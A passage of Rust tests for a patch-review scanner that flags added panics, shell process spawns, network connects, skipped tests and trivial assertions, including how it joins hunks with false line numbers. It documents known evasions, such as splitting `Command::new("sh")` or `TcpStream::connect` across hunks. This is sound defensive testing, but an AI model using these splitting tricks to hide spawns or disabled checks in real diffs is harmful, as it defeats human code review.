    ///   whatever message follows), and nowhere else: a hunk side is read as text that ends
    ///   there, and nothing is inferred from how it ends. That is 173 of the 265, pinned
    ///   here so that a form read at an edge shows (round 16 read forms at the end of a
    ///   side and had 201; round 17 read one, a method's name and `::`, and had 178, the two
    ///   more being the cuts after `.unwrap ::` and `.unwrap :: <`; round 18 had 176, the
    ///   three more being a skip's attribute cut before its `]`: after `ignore =`, after
    ///   `ignore = why` and after the `cfg_attr` list's `)`, which round 19 reads only
    ///   whole). The other 92 are declared misses: a
    ///   cut straight after or before the bare word (`x.` / `unwrap()`, `x.unwrap` / `()`,
    ///   `Command` / `::new`, `todo` / `!()`), after a path's `::` (`Command::` / `new`),
    ///   after a stub's `!`, inside an assertion before the comma or bracket that ends its
    ///   truth, between `#`, `#[` or the attribute's name and what follows, inside a
    ///   `cfg_attr` list (also straight after its `ignore` or its `)`), a skip's attribute
    ///   anywhere before its `]`, after a method's name and its
    ///   `::` or `::<`, inside generic arguments, and a function passed as a value cut
    ///   before its name (`Option::` / `unwrap`). A construct cut twice, its word alone in a
    ///   hunk of its own, is one too (the review's `alone.patch`).
    #[test]
    fn a_cut_is_read_by_the_join_under_one_true_number_and_apart_only_where_a_half_is_whole() {
        let has = |patch: &str, signal: S| {
            file_evidence(&parse(patch).unwrap().remove(0))
                .iter()
                .any(|item| item.signal == signal)
        };
        let (mut cuts, mut found_apart) = (0, 0);
        for (signal, added, text) in CUT_CONSTRUCTS {
            let tokens: Vec<&str> = text.split(' ').collect();
            for cut in 1..tokens.len() {
                let (first, second) = (tokens[..cut].join(" "), tokens[cut..].join(" "));
                // the second hunk begins at old line 12 and new line 13 (added halves), or
                // at old line 13 and new line 12 (removed halves)
                let two = |old: u32, new: u32| {
                    if added {
                        format!(
                            "--- a/src/c.rs\n+++ b/src/c.rs\n@@ -10,2 +10,3 @@\n fn above() {{}}\n+    {first}\n \n@@ -{old},1 +{new},2 @@\n+    {second}\n fn below() {{}}\n"
                        )
                    } else {
                        format!(
                            "--- a/src/c.rs\n+++ b/src/c.rs\n@@ -10,3 +10,2 @@\n fn above() {{}}\n-    {first}\n \n@@ -{old},2 +{new},1 @@\n-    {second}\n fn below() {{}}\n"
                        )
                    }
                };
                let (old, new) = if added { (12, 13) } else { (13, 12) };
                for (what, patch) in [
                    ("true numbers", two(old, new)),
                    ("a false new number", two(old, new + 50)),
                    ("a false old number", two(old + 50, new)),
                ] {
                    assert!(
                        has(&patch, signal),
                        "{signal:?} of {first:?} and {second:?} with {what}"
                    );
                }
                cuts += 1;
                found_apart += usize::from(has(&two(old + 50, new + 70), signal));
            }
        }
        assert_eq!((cuts, found_apart), (265, 173));
    }

    /// The joins of round 14, by round 14's rule as it was written then (a small copy, to
    /// compare with): a hunk with no old line that is not the top goes after the last hunk
    /// so far that must end the file; then, in the order of the patch, a hunk goes after the
    /// first hunk of the patch that has old lines and ends before its old position, if
    /// nothing follows that one yet. The runs of more than one hunk: those Git must make,
    /// and those the positions add to them.
    fn joins_of_round_14(file: &ReviewFile) -> Vec<Vec<usize>> {
        let hunks = &file.patch_twin.hunks;
        let old_lines: Vec<u64> = hunks
            .iter()
            .map(|hunk| {
                hunk.lines
                    .iter()
                    .filter(|line| line.kind != PatchLineKind::Added)
                    .count() as u64
            })
            .collect();
        let top: Vec<bool> = (0..hunks.len())
            .map(|index| placed_at_top(file.status, &hunks[index], index == 0))
            .collect();
        let mut must: Vec<Option<usize>> = vec![None; hunks.len()];
        let mut followed = vec![false; hunks.len()];
        let mut ends_file = None;
        for (index, hunk) in hunks.iter().enumerate() {
            if old_lines[index] == 0
                && !top[index]
                && let Some(earlier) = ends_file
            {
                must[index] = Some(earlier);
                followed[earlier] = true;
            }
            if hunk
                .lines
                .last()
                .is_none_or(|line| line.kind != PatchLineKind::Context)
            {
                ends_file = Some(index);
            }
        }
        let mut ends_before = std::collections::HashMap::new();
        for (index, hunk) in hunks.iter().enumerate() {
            if let Some(start) = hunk.old_start
                && old_lines[index] > 0
            {
                ends_before
                    .entry(u64::from(start) + old_lines[index])
                    .or_insert(index);
            }
        }
        let mut before = must.clone();
        for (index, hunk) in hunks.iter().enumerate() {
            let (None, false, Some(start)) = (before[index], top[index], hunk.old_start) else {
                continue;
            };
            let position = u64::from(start) + u64::from(old_lines[index] == 0);
            if let Some(&earlier) = ends_before.get(&position)
                && earlier != index
                && !followed[earlier]
            {
                before[index] = Some(earlier);
                followed[earlier] = true;
            }
        }
        let runs = |before: &[Option<usize>]| {
            let mut after = vec![None; hunks.len()];
            for (index, earlier) in before.iter().enumerate() {
                if let Some(earlier) = earlier {
                    after[*earlier] = Some(index);
                }
            }
            (0..hunks.len())
                .filter(|index| before[*index].is_none())
                .map(|start| {
                    std::iter::successors(Some(start), |index| after[*index]).collect::<Vec<_>>()
                })
                .filter(|run| run.len() > 1)
                .collect::<Vec<_>>()
        };
        let mut out = runs(&must);
        for run in runs(&before) {
            if !out.contains(&run) {
                out.push(run);
            }
        }
        out
    }

    /// Eighth independent review, IR8-M-1: a hint that a later round added takes no join
    /// away that an earlier rule made. The review's patches, on its file `f.rs` (ten lines;
    /// lines 3 to 7 are `let d = c * 2;`, `debug_assert!(`, `a < b,`, the message, and
    /// `let e = d + 1;`), each checked there with plain `git apply --check -v`:
    ///
    /// - `decoy2.patch`: a hunk that changes the last line; `@@ -4,0 +60,1 @@` with one added
    ///   comment line (Git puts it at the end, after the first, whatever its numbers); and
    ///   two hunks that touch by their old numbers, the second with a false new number,
    ///   which turn the assertion into `debug_assert!(true, …)`. Round 14 joined the two and
    ///   reported the assertion. Round 15 let a hunk with no old line stand for the position
    ///   it names, kept one hunk for a position, the first of the patch, and so the comment
    ///   hunk took the place of the hunk that truly ends before line 5: nothing was
    ///   reported, and with `-20,0` for `-4,0`, a number Git never reads, it was.
    /// - `decoy.patch`: the comment hunk written first. It has no hunk to go after, and by
    ///   round 14's rule it then takes the place after the first of the two (it stands
    ///   "after line 4"); the second finds that place taken. Neither round found this one.
    ///   Now the two that have old lines are one text for plain Git, whatever a hunk with
    ///   none says, and by the numbers alone the three are one, the comment between.
    /// - `triple.patch`: the same with the three in the order of the file.
    /// - `selfshadow.patch`: a hunk with no old line written BEFORE the hunk it follows
    ///   found itself in the table and gave up.
    #[test]
    fn a_later_hint_takes_no_earlier_join_away() {
        let text = |hunks: &[usize]| Text {
            hunks: hunks.to_vec(),
            top: false,
        };
        let existing =
            |hunks: &str| unplaced(&format!("--- a/f.rs\n+++ b/f.rs\n{hunks}")).remove(0);
        let last = "@@ -10,1 +50,1 @@\n-fn main() { println!(\"{}\", check(1, 2)); }\n+fn main() { println!(\"{}\", check(1, 3)); }\n";
        let first =
            "@@ -3,2 +3,2 @@\n-    let d = c * 2;\n+    let d = c * 3;\n     debug_assert!(\n";
        let second = |new: u32| {
            format!(
                "@@ -5,3 +{new},3 @@\n-        a < b,\n+        true,\n         \"a must be below b\");\n     let e = d + 1;\n"
            )
        };
        let assertion = |line: u32| [(S::TrivialAssert, Basis::Hunk, line)];
        for decoy in ["@@ -4,0 +60,1 @@", "@@ -20,0 +60,1 @@"] {
            let file = existing(&format!("{last}{decoy}\n+// end\n{first}{}", second(30)));
            let all = texts(&file);
            assert!(all.contains(&text(&[2, 3])), "{decoy}: {all:?}");
            assert_eq!(found(&file), assertion(30), "{decoy}");
            for run in joins_of_round_14(&file) {
                assert!(all.iter().any(|text| text.hunks == run), "{decoy}: {run:?}");
            }
        }
        // `decoy.patch`
        let file = existing(&format!("@@ -4,0 +40,1 @@\n+// end\n{first}{}", second(30)));
        assert_eq!(
            texts(&file),
            [
                text(&[0]),
                text(&[1]),
                text(&[2]),
                // round 14's rule: the comment after the first of the two, the second alone
                text(&[1, 0]),
                // for plain Git, the two that have old lines, whatever a hunk with none says
                text(&[1, 2]),
                // and by the numbers alone, the three in the order of their positions
                text(&[1, 0, 2])
            ]
        );
        assert_eq!(found(&file), assertion(30));
        // `triple.patch`
        let file = existing(&format!(
            "{first}@@ -4,0 +70,1 @@\n+        // the condition\n{}",
            second(90)
        ));
        assert_eq!(
            texts(&file),
            [
                text(&[0]),
                text(&[1]),
                text(&[2]),
                text(&[0, 1]),
                text(&[0, 2]),
                text(&[0, 1, 2])
            ]
        );
        assert_eq!(found(&file), assertion(90));
        // and with code in the hunk of added lines, which read between the two would part
        // the assertion from its condition: the two are still read together
        let file = existing(&format!(
            "{first}@@ -4,0 +70,1 @@
+        x); check(
{}",
            second(90)
        ));
        assert_eq!(found(&file), assertion(90));
        // where no hunk with old lines ends before a position, a hunk with none stands for
        // it, and can be followed in its turn: three hunks of added lines at one old line
        let file = existing(
            "@@ -4,0 +40,1 @@
+    let v = opt.
@@ -4,0 +50,1 @@
+    unwrap
@@ -4,0 +60,1 @@
+    ();
",
        );
        assert_eq!(
            texts(&file),
            [text(&[0]), text(&[1]), text(&[2]), text(&[0, 1, 2])]
        );
        assert_eq!(found(&file), [(S::PanicPathAdded, Basis::Hunk, 40)]);
        // `selfshadow.patch`: the hunk with no old line stands after line 4, where the hunk
        // written after it ends. It is not its own predecessor.
        let file = existing(
            "@@ -4,0 +40,2 @@\n+        true ||\n+        a < b,\n@@ -3,2 +3,2 @@\n-    let d = c * 2;\n+    let d = c * 3;\n-    debug_assert!(\n+    assert!(\n",
        );
        let all = texts(&file);
        assert!(all.contains(&text(&[1, 0])), "{all:?}");
        // What stays, and is the declared way to part two hunks: two hunks that both have
        // old lines and both say they end before line 5, the false one written first. The
        // hunk at line 5 goes after the first of them.
        let file = existing(&format!(
            "@@ -3,2 +60,2 @@\n context\n-gone\n+here\n{first}{}",
            second(30)
        ));
        assert_eq!(
            texts(&file),
            [text(&[0]), text(&[1]), text(&[2]), text(&[0, 2])]
        );
        assert_eq!(found(&file), []);
    }

    /// What a scan holds in memory beside the patch: one reading of one text at a time, so
    /// never more lines than the longest text of the file has, however many texts a hunk
    /// stands in and however many readings a text has (ninth independent review, IR9-L-3
    /// and IR9-L-6: memory was stated as a factor measured on three shapes, the reviewer's
    /// shapes gave a larger one, and no test held anything). Counted by the readings
    /// themselves ([`view_lines_peak`]):
    ///
    /// - hunks apart: the lines of the longest hunk, not of the file;
    /// - the same hunks touching by true numbers, which are one text: all their lines, once
    ///   (the shape the reviewer measured at 2.6 times the release: every line of the file
    ///   is held a second time, for each side it is on);
    /// - a hunk that stands in several texts, and a Rust fragment that is read from several
    ///   starts: still the longest text, once.
    ///
    /// It counts the lines of the code views a reading holds, not memory: what else a
    /// reading might hold for a text (a copy of a view, a cache) is not counted here, and the
    /// memory figures of `docs/reference/risk-ranking.md` are measured, not held by this test
    /// (tenth independent review, its weak tests).
    #[test]
    fn a_scan_holds_one_reading_of_one_text_at_a_time() {
        let longest = |file: &ReviewFile| {
            texts(file)
                .iter()
                .map(|text| {
                    text.hunks
                        .iter()
                        .map(|index| file.patch_twin.hunks[*index].lines.len())
                        .sum::<usize>()
                })
                .max()
                .unwrap_or(0) as u64
        };
        let peak = |file: &ReviewFile| {
            let _ = view_lines_peak();
            let found = file_evidence(file).len();
            (view_lines_peak(), found)
        };
        let hunks = |path: &str, count: usize, step: usize, rows: usize, line: &str| {
            let mut patch = format!("--- a/{path}\n+++ b/{path}\n");
            for n in 0..count {
                let at = 2 + step * n;
                let _ = writeln!(patch, "@@ -{at},{rows} +{at},{rows} @@");
                for row in 0..rows - 1 {
                    let _ = writeln!(patch, " context {n} {row}");
                }
                let _ = writeln!(patch, "-old\n+{line}");
            }
            unplaced(&patch).remove(0)
        };
        for (path, line) in [
            ("src/a.rs", "    let s = \"open; x.unwrap();"),
            ("src/a.rs", "    x.unwrap();"),
            ("tools/a.py", "os.system(cmd)"),
        ] {
            // 200 hunks of 21 lines, 50 lines apart: nothing joins them
            let apart = hunks(path, 200, 50, 20, line);
            assert_eq!(joined_hunks(&apart), [false; 200]);
            assert_eq!(peak(&apart).0, 21, "{path} {line}");
            // the same hunks, each beginning where the last one ended: one text
            let touching = hunks(path, 200, 20, 20, line);
            assert_eq!(joined_hunks(&touching), [true; 200]);
            assert_eq!(longest(&touching), 200 * 21);
            let (held, found) = peak(&touching);
            assert_eq!(held, 200 * 21, "{path} {line}");
            assert!(
                found >= 200 || line.contains("open"),
                "{path} {line}: {found}"
            );
        }
        // a hunk in several texts (the review's `decoy.patch` shape: three joined texts)
        let several = unplaced(
            "--- a/f.rs\n+++ b/f.rs\n@@ -4,0 +40,1 @@\n+// end\n@@ -3,2 +3,2 @@\n-    let d = c * 2;\n+    let d = c * 3;\n     debug_assert!(\n@@ -5,3 +30,3 @@\n-        a < b,\n+        true,\n         \"a must be below b\");\n     let e = d + 1;\n",
        )
        .remove(0);
        assert_eq!(texts(&several).len(), 6);
        assert_eq!((longest(&several), peak(&several).0), (8, 8));
    }

    /// A hunk is not put after the end of the run it begins, and the next hunk that ends
    /// before its place is taken instead. Here the first hunk written (old lines 10 and 11)
    /// goes after the third, a hunk of added lines that says it stands after line 9; Git
    /// must put that third after the second, which ends the file and begins at line 12. So
    /// the second begins a run that the first ends, and the first says it ends before line
    /// 12: it is passed over, and the fourth, which says the same, is taken.
    #[test]
    fn the_end_of_the_run_a_hunk_begins_is_not_put_before_it() {
        let file = unplaced(
            "--- a/src/r.rs\n+++ b/src/r.rs\n@@ -10,2 +10,2 @@\n-a\n+b\n c\n@@ -12,1 +12,1 @@\n-d\n+e\n@@ -9,0 +90,1 @@\n+f\n@@ -10,2 +70,2 @@\n-g\n+h\n i\n",
        )
        .remove(0);
        let runs: Vec<Vec<usize>> = joined_texts(&file)
            .into_iter()
            .map(|text| text.hunks)
            .collect();
        assert!(runs.contains(&vec![3, 1, 2, 0]), "{runs:?}");
        for run in &runs {
            let mut hunks = run.clone();
            hunks.sort_unstable();
            hunks.dedup();
            assert_eq!(hunks.len(), run.len(), "{run:?}");
        }
    }

    /// What the joins do not see and the documents declare, pinned so that a change to it
    /// shows (ninth independent review, IR9-M-1 and IR9-L-4; each needs a writer who sets
    /// out to, and none is lower than release 0.8.3, which joins nothing).
    ///
    /// - **Hunks at the top.** A hunk whose old position is 0, or is 1 and that holds an old
    ///   line, is the top of its file to the reader, follows nothing and is read from the
    ///   start of a file only. `git apply --unidiff-zero` 2.56.0 puts every hunk at old
    ///   position 0 at line 1, the one written later ABOVE the one written earlier, and a
    ///   hunk at old position 1 under them (run in a scratch repository: `twotop.patch`,
    ///   "Hunk #1 succeeded at 1 (offset -2 lines)", and `topone.patch`, whose every number
    ///   is true, "Applied patch m.rs cleanly"; plain `git apply` refuses both). So
    ///   `opt.unwrap` and `()` stand together in the result, and nothing here reads them
    ///   together. A reading that did would be one more family of joins; it is declared
    ///   instead, as the hunk that an applier puts inside another is.
    /// - **A created file in several hunks at old position 0** (tenth independent review,
    ///   IR10-L-1): `--unidiff-zero` stacks them the same way, the later one above, where
    ///   the reader joins a created file's hunks in the order written.
    /// - **The mirror of the declared decoy.** Two hunks touch by a true number, and a third
    ///   that has lines on that side says falsely that it BEGINS at the line where they
    ///   touch, written between them: the first goes before the first hunk of the patch
    ///   that says it begins there (`mirror.patch`; Git: "Hunk #2 succeeded at 7 (offset 3
    ///   lines)"). Written after both, the third takes nothing.
    #[test]
    fn what_the_joins_do_not_see_is_what_the_documents_declare() {
        let text = |hunks: &[usize], top: bool| Text {
            hunks: hunks.to_vec(),
            top,
        };
        let existing =
            |hunks: &str| unplaced(&format!("--- a/m.rs\n+++ b/m.rs\n{hunks}")).remove(0);
        // `twotop.patch`
        let twotop = existing(
            "@@ -0,0 +3,2 @@\n+    ()\n+}\n@@ -0,0 +1,2 @@\n+pub fn boom(opt: Option<u8>) -> u8 {\n+    opt.unwrap\n",
        );
        assert_eq!(texts(&twotop), [text(&[0], true), text(&[1], true)]);
        assert_eq!(found(&twotop), []);
        // `topone.patch`
        let topone = existing(
            "@@ -0,0 +1,2 @@\n+pub fn boom(opt: Option<u8>) -> u8 {\n+    opt.unwrap\n@@ -1,1 +3,3 @@\n+    ()\n+}\n fn main() {\n",
        );
        assert_eq!(texts(&topone), [text(&[0], true), text(&[1], true)]);
        assert_eq!(found(&topone), []);
        // the same four lines with a second hunk that is no top are read together
        let topthen = existing(
            "@@ -0,0 +1,2 @@\n+pub fn boom(opt: Option<u8>) -> u8 {\n+    opt.unwrap\n@@ -1,0 +3,2 @@\n+    ()\n+}\n",
        );
        assert_eq!(found(&topthen), [(S::PanicPathAdded, Basis::Hunk, 2)]);
        // `mirror.patch` and its control
        let mirror = |decoy: &str, order: [usize; 3]| {
            let hunks = [
                "@@ -2,2 +2,2 @@\n-    let _unused = 0;\n+    let _used = 0;\n     debug_assert!(\n".to_owned(),
                format!("{decoy}\n-    let z = 3;\n+    let z = 4;\n     let w = 5;\n"),
                "@@ -4,2 +4,2 @@\n-        a < b,\n+        true,\n         \"a must be below b\"\n".to_owned(),
            ];
            existing(&order.map(|at| hunks[at].as_str()).concat())
        };
        let assertion = [(S::TrivialAssert, Basis::Hunk, 4)];
        // the decoy between the two, claiming the line they touch at: declared
        assert_eq!(found(&mirror("@@ -4,2 +4,2 @@", [0, 1, 2])), []);
        // with its true numbers, and written after the two with its false ones: found
        assert_eq!(found(&mirror("@@ -7,2 +7,2 @@", [0, 1, 2])), assertion);
        assert_eq!(found(&mirror("@@ -4,2 +4,2 @@", [0, 2, 1])), assertion);
        // a created file in several hunks at old position 0 (tenth independent review,
        // IR10-L-1): `git apply --unidiff-zero` puts the later hunk ABOVE the earlier one
        // (plain `git apply` refuses), and the reader joins them in the order written. So
        // `newtwotop.patch` (Git's result holds `opt.unwrap` / `()`, compiles and panics) is
        // a declared miss, and `newtop-natural.patch` (Git's result has no call) a declared
        // false positive.
        let created = |hunks: &str| {
            unplaced(&format!(
                "diff --git a/m.rs b/m.rs\nnew file mode 100644\n--- /dev/null\n+++ b/m.rs\n{hunks}"
            ))
            .remove(0)
        };
        let newtwotop = created(
            "@@ -0,0 +3,3 @@\n+    ()\n+}\n+fn main() { boom(None); }\n@@ -0,0 +1,2 @@\n+pub fn boom(opt: Option<u8>) -> u8 {\n+    opt.unwrap\n",
        );
        assert_eq!(found(&newtwotop), []);
        let natural = created(
            "@@ -0,0 +1,2 @@\n+pub fn boom(opt: Option<u8>) -> u8 {\n+    opt.unwrap\n@@ -0,0 +3,3 @@\n+    ()\n+}\n+fn main() { boom(None); }\n",
        );
        assert_eq!(found(&natural), [(S::PanicPathAdded, Basis::Hunk, 2)]);
    }

    /// The same as a property (IR8-M-1): over generated sections of two to six hunks with
    /// every kind of number, true and false, in any order, with hunks that have no line on a
    /// side among them, each run that round 14's rule makes ([`joins_of_round_14`]) is a
    /// text now, hunk for hunk. And what a set of joins must be whatever the numbers: no
    /// hunk twice in a text, no text made twice, and a hunk in at most six joined texts
    /// (seven with the hunk alone: the bound of [`joined_texts`]).
    #[test]
    fn every_join_of_round_14_is_a_text_whatever_else_the_numbers_say() {
        const BODIES: [&str; 6] = [
            " c\n+a\n c\n",
            "+a\n",
            "-r\n",
            " c\n-r\n+a\n",
            "-r\n+a\n c\n",
            "+a\n+b\n",
        ];
        let mut seed = 0x2026_1115_0008_u64;
        let mut next = move || {
            seed = seed
                .wrapping_mul(6_364_136_223_846_793_005)
                .wrapping_add(1_442_695_040_888_963_407);
            (seed >> 33) as usize
        };
        let (mut made, mut more) = (0, 0);
        for case in 0..40_000 {
            let mut patch = "--- a/src/g.rs\n+++ b/src/g.rs\n".to_owned();
            for _ in 0..2 + next() % 5 {
                let body = BODIES[next() % BODIES.len()];
                let old = body.lines().filter(|line| !line.starts_with('+')).count();
                let new = body.lines().filter(|line| !line.starts_with('-')).count();
                // few positions, so that hunks name the same ones; now and then one far off
                let mut number = || {
                    if next() % 8 == 0 {
                        40 + next() % 3
                    } else {
                        next() % 9
                    }
                };
                let (at_old, at_new) = (number(), number());
                let _ = write!(patch, "@@ -{at_old},{old} +{at_new},{new} @@\n{body}");
            }
            let file = unplaced(&patch).remove(0);
            let now = joined_texts(&file);
            let then = joins_of_round_14(&file);
            for run in &then {
                assert!(
                    now.iter().any(|text| text.hunks == *run),
                    "case {case}: {run:?} of\n{patch}"
                );
            }
            made += usize::from(!then.is_empty());
            more += usize::from(now.len() > then.len());
            for (place, text) in now.iter().enumerate() {
                let mut hunks = text.hunks.clone();
                hunks.sort_unstable();
                hunks.dedup();
                assert_eq!(hunks.len(), text.hunks.len(), "case {case}: {text:?}");
                assert!(text.hunks.len() > 1, "case {case}");
                assert!(!now[..place].contains(text), "case {case}: {text:?} twice");
            }
            for index in 0..file.patch_twin.hunks.len() {
                let stands_in = now
                    .iter()
                    .filter(|text| text.hunks.contains(&index))
                    .count();
                assert!(
                    stands_in <= 6,
                    "case {case}: hunk {index} in {stands_in}\n{patch}"
                );
            }
        }
        // the cases are of the kind that matters
        assert!(made > 20_000 && more > 10_000, "{made} {more}");
    }

    /// A side that began inside a raw string opened with several `#` is read to the quote
    /// that truly ends it, whatever quotes its text holds (seventh independent review,
    /// IR7-M-1: the review's `html.patch`, the plain output of `git diff` for a test whose
    /// page is a raw string opened with `r##"`; the first quote with a `#` after it is in
    /// `href="#top"`, round 13 and round 14 ended the string there and lost both panic
    /// paths, and release 0.8.3 never had that signal). The quote that ends the string has
    /// more `#` after it than any quote before it, and the side is read for each such
    /// record.
    #[test]
    fn a_raw_string_ends_at_a_quote_that_sets_a_record_of_hashes() {
        assert_eq!(
            quote_hash_records(&["plain", "a \"quote\" and # apart"]),
            []
        );
        assert_eq!(quote_hash_records(&["<a href=\"#top\">", "\"##;"]), [1, 2]);
        assert_eq!(quote_hash_records(&["\"## \"# \"###", "\"####"]), [2, 3, 4]);
        // no more than the bound, lowest first
        assert_eq!(
            quote_hash_records(&["\"# \"## \"### \"#### \"##### \"######"]),
            [1, 2, 3, 4]
        );
        let html = "diff --git a/tests/page.rs b/tests/page.rs\n--- a/tests/page.rs\n+++ b/tests/page.rs\n@@ -11,6 +11,7 @@ fn links_are_counted() {\n <a href=\"#top\">Top</a>\n <a href=\"https://example.com/docs\">Docs</a>\n \"##;\n-    let n = parse(html);\n-    assert!(n.is_ok());\n+    let n = parse(html).unwrap();\n+    let out = std::process::Command::new(\"true\").status().unwrap();\n+    assert!(n > 0 && out.success());\n }\n";
        assert_eq!(
            found_in(html),
            [
                (S::PanicPathAdded, Basis::Lexical, 14),
                (S::ProcessSpawn, Basis::Lexical, 15),
                (S::PanicPathAdded, Basis::Lexical, 15),
            ]
        );
        // The bound. A page in a raw string whose text holds quotes with one, two and three
        // `#`, and a link, ended by a quote with four: the fourth record, and the call after
        // it is found. One more level (quotes with up to four `#` in the text, ended by five)
        // is past the readings: the declared miss. (No other reading has that call: read
        // from code or from inside an ordinary string, the link's `//` and the last quote
        // leave the added line inside a string.)
        let page = |inner: &str, end: &str| {
            format!(
                "--- a/tests/deep.rs\n+++ b/tests/deep.rs\n@@ -20,4 +20,5 @@\n <a href=\"#a\"> \"## \"###{inner}\n <a href=\"https://example.com/docs\">Docs</a>\n \"{end};\n+    let n = load().unwrap();\n }}\n"
            )
        };
        assert_eq!(
            found_in(&page("", "####")),
            [(S::PanicPathAdded, Basis::Lexical, 23)]
        );
        assert_eq!(found_in(&page(" \"####", "#####")), []);
    }

    /// A construct cut in two by hunks that nothing joins (seventh independent review, the
    /// declared limit `cutpair.patch`: two hunks that touch while the second's position says
    /// they do not; plain `git apply --check -v`: rc 0 and no offset line; rustc compiles
    /// the result). One true number joins the two. With both numbers false nothing does,
    /// and the construct is found only where one half holds it whole: a hunk side is read
    /// as text that ends there, and nothing is inferred from how it ends. Rounds 15 to 17
    /// read forms at the end of a side, each time on an argument (no honest line ends so;
    /// every continuation the grammar allows is the construct), and each time a reviewer
    /// wrote the honest line:
    ///
    /// - round 15 a bare `Command` (`pub fn command() -> Command`, Vesper, VD3R15-M-1);
    /// - round 16 `Command::` (`const X: u8 = Command::` and `VERSION;`, Vesper,
    ///   VD3R16-M-1), and `assert!(true` (rustfmt's layout of a long condition that begins
    ///   with `true`, ninth independent review, IR9-M-2), and `todo!` (the end of a
    ///   sentence in a comment the hunk does not open, IR9-L-5);
    /// - round 17 `.unwrap::` and `.expect::<` (in a macro that takes any tokens it goes on as
    ///   `NOT_A_CALL` and the program compiles: Vesper, VD3R17-M-1; after a range `unwrap` is
    ///   a free function: tenth independent review, IR10-L-3).
    ///
    /// So a stub cut after `todo!`, a spawn cut after `Command::`, an assertion cut after
    /// its `true`, an attribute cut after its name and a method call cut after its `::` are
    /// declared misses behind two false numbers, as a call cut after `.unwrap` is; each
    /// takes a writer who sets out to.
    #[test]
    fn a_construct_cut_by_hunks_that_nothing_joins_is_found_only_where_a_half_holds_it_whole() {
        let existing =
            |hunks: &str| unplaced(&format!("--- a/cut.rs\n+++ b/cut.rs\n{hunks}")).remove(0);
        let pair = |first: &str, second: &str, header: &str| {
            existing(&format!(
                "@@ -1,2 +1,3 @@\n fn f(opt: Option<u32>) -> u32 {{\n+{first}\n \n{header}\n+{second}\n     a\n }}\n"
            ))
        };
        let apart = "@@ -40,2 +50,3 @@";
        let numbers = ["@@ -3,2 +4,3 @@", "@@ -40,2 +4,3 @@", "@@ -3,2 +50,3 @@"];
        // the call: found by the join when a number is true, and not when both are false
        let call = [(S::PanicPathAdded, Basis::Hunk, 2)];
        for header in numbers {
            assert_eq!(
                found(&pair("    let v = opt.unwrap", "    ();", header)),
                call
            );
        }
        assert_eq!(found(&pair("    let v = opt.unwrap", "    ();", apart)), []);
        assert_eq!(found(&pair("    let v = opt.", "    unwrap();", apart)), []);
        // what rounds 15 to 17 read there and is no evidence: each is found by the join
        // under one true number, and not behind two false ones
        for first in ["    let v = opt.unwrap::", "    let v = opt.expect::<"] {
            let second = if first.ends_with('<') {
                "    u8>(m);"
            } else {
                "    <u8>();"
            };
            for header in numbers {
                assert_eq!(
                    found(&pair(first, second, header)),
                    call,
                    "{first} {header}"
                );
            }
            assert_eq!(found(&pair(first, second, apart)), [], "{first}");
        }
        for (first, second, signal) in [
            ("    todo!", "    ();", S::StubAdded),
            (
                "    let c = std::process::Command::",
                "    new(\"sh\");",
                S::ProcessSpawn,
            ),
            ("    let c = Command::", "    new(\"sh\");", S::ProcessSpawn),
            (
                "    let s = TcpStream::",
                "    connect(a);",
                S::NetworkFetch,
            ),
            ("#[ignore", "]", S::TestSkipped),
            ("#[allow", "(dead_code)]", S::CheckSuppressed),
            ("    assert!(true", "    );", S::TrivialAssert),
            ("    let c = Command", "    ::new(\"sh\");", S::ProcessSpawn),
            (
                "    let s = TcpStream",
                "    ::connect(a);",
                S::NetworkFetch,
            ),
            ("    let rest = todo", "    !();", S::StubAdded),
            ("    assert", "    !(true);", S::TrivialAssert),
        ] {
            for header in numbers {
                assert_eq!(
                    found(&pair(first, second, header)),
                    [(signal, Basis::Hunk, 2)],
                    "{first} {header}"
                );
            }
            // `std::process::Command` is a construct whole in the first half
            let whole = if first.contains("process::Command") {
                vec![(signal, Basis::Lexical, 2)]
            } else {
                vec![]
            };
            assert_eq!(found(&pair(first, second, apart)), whole, "{first}");
        }
        // The reviewers' patches, each as `git diff -U0` wrote it, each in a file that has
        // no such construct. Vesper, round 15: a return type named `Command`.
        let honest = existing(
            "@@ -3 +3 @@ struct Command;\n-fn command() -> Command\n+pub fn command() -> Command\n",
        );
        assert_eq!(found(&honest), []);
        // Vesper, round 16 (`command-colon.patch`): a constant of a type named `Command`,
        // the path going on on the next line
        let honest = existing(
            "@@ -7 +7 @@ impl Command { const VERSION: u8 = 1; }\n-const X: u8 = Other::\n+const X: u8 = Command::\n",
        );
        assert_eq!(found(&honest), []);
        // Ninth independent review (`asserttrue-u0.patch`): rustfmt's layout of
        // `assert!(true && "…".len() > limit)`, the operator line unchanged
        let honest = existing(
            "@@ -2,2 +2,2 @@ pub fn check(limit: usize) {\n-    debug_assert!(\n-        cfg!(debug_assertions)\n+    assert!(\n+        true\n",
        );
        assert_eq!(found(&honest), []);
        // and its `prose.patch`: a line of a block comment that the hunk does not open
        let honest = existing(
            "@@ -12 +12 @@\n- * The fast path is not written yet.\n+ * The fast path is still a todo!\n",
        );
        assert_eq!(found(&honest), []);
        // Vesper, round 17 (`macro-token-tree.patch`): in `discard! { … }`, a macro that
        // takes any tokens, `value.unwrap::` goes on as `NOT_A_CALL`; it compiles and calls
        // nothing
        let honest =
            existing("@@ -7 +7 @@ fn main() {\n-        value.other::\n+        value.unwrap::\n");
        assert_eq!(found(&honest), []);
        // tenth independent review (`range-u0.patch`): `let r = 0..unwrap::` and `<u8>();`,
        // a range whose end calls a free function named `unwrap`
        let honest = existing(
            "@@ -5 +5 @@ fn main() {\n-    let r = 1..unwrap::\n+    let r = 0..unwrap::\n",
        );
        assert_eq!(found(&honest), []);
    }

    /// `#[ignore(…)]` switches a test off where the lint `ill_formed_attribute_input` is
    /// allowed: the lint is deny by default, `[lints.rust] ill_formed_attribute_input =
    /// "allow"` in `Cargo.toml` allows it, and the test compiles and is ignored (tenth
    /// independent review, IR10-M-1: `ignparen.patch`, a real `git diff`; rustc 1.99.1, two
    /// tests ignored). As an attribute of its own in a `cfg_attr` list it does the same. And
    /// the bare `ignore` that an ordinary `git diff -U0` of rustfmt output ends a hunk on
    /// (`cfgu0.patch`: rustfmt writes a long condition over lines and `ignore` alone above
    /// `)]`) is not read: it can go on as `ignore::case`, and a hunk side is read as text that
    /// ends there. That one is an ordinary declared miss (the coordinator's ruling of round
    /// 17, kept in round 18). Since round 19 a skip is read only where the side holds its
    /// attribute whole (but for a seventeenth nested `cfg_attr` list, taken to hold one), and
    /// the same layout with a reason, `ignore = "…"` alone above `)]`, is the same ordinary miss
    /// (rounds 13 to 18 read it). Neither is `-U0` only: wherever a hunk ends between the
